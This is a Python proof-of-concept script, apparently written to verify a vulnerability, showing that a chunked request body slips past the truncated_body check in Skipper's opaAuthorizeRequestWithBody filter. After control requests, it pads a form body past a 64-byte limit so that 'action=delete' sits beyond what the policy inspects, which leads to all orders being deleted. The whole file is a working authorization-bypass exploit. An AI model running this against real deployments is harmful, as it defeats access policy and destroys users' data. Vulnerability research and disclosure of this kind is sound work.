#!/usr/bin/env python3
"""Chunked request body bypasses the truncated_body check in Skipper's opaAuthorizeRequestWithBody.
usage: python3 -I proof.py http://127.0.0.1:9090"""
import sys, http.client, urllib.parse

base = urllib.parse.urlsplit(sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:9090')
HOST, PORT = base.hostname, base.port or 80
FORM = 'application/x-www-form-urlencoded'

def post(body, chunked):
    c = http.client.HTTPConnection(HOST, PORT, timeout=15)
    c.putrequest('POST', '/orders')
    c.putheader('Content-Type', FORM)
    if chunked:
        c.putheader('Transfer-Encoding', 'chunked')
        c.endheaders()
        c.send(b'%x\r\n%s\r\n0\r\n\r\n' % (len(body), body))
    else:
        c.putheader('Content-Length', str(len(body)))
        c.endheaders()
        c.send(body)
    r = c.getresponse(); data = r.read(); c.close()
    return r.status, data

def deleted(st, data):
    return st == 200 and b'all orders deleted' in data

ok = True
# Controls: the policy normally works.
st, d = post(b'action=order', False);  print('control allowed order       :', st, d[:80]); ok &= (st == 200 and not deleted(st, d))
st, d = post(b'action=delete', False); print('control small delete (CL)   :', st, d[:80]); ok &= not deleted(st, d) and st == 403
st, d = post(b'action=delete', True);  print('control small delete (chunk):', st, d[:80]); ok &= not deleted(st, d) and st == 403
# Body over the 64-byte limit: the first 64 bytes are harmless, action=delete comes after them.
big = b'action=order&pad=' + b'X' * 60 + b'&action=delete'
st, d = post(big, False); print('control big delete (CL)     :', st, d[:80]); ok &= not deleted(st, d) and st == 403
if not ok:
    print('controls failed; the server does not behave as expected'); sys.exit(1)
# Gap: same body, sent chunked (no Content-Length) -> truncated_body stays false.
st, d = post(big, True); print('GAP big delete (chunked)    :', st, d[:120])
if deleted(st, d):
    print('PROOF: OK'); sys.exit(0)
print('gap not shown'); sys.exit(1)
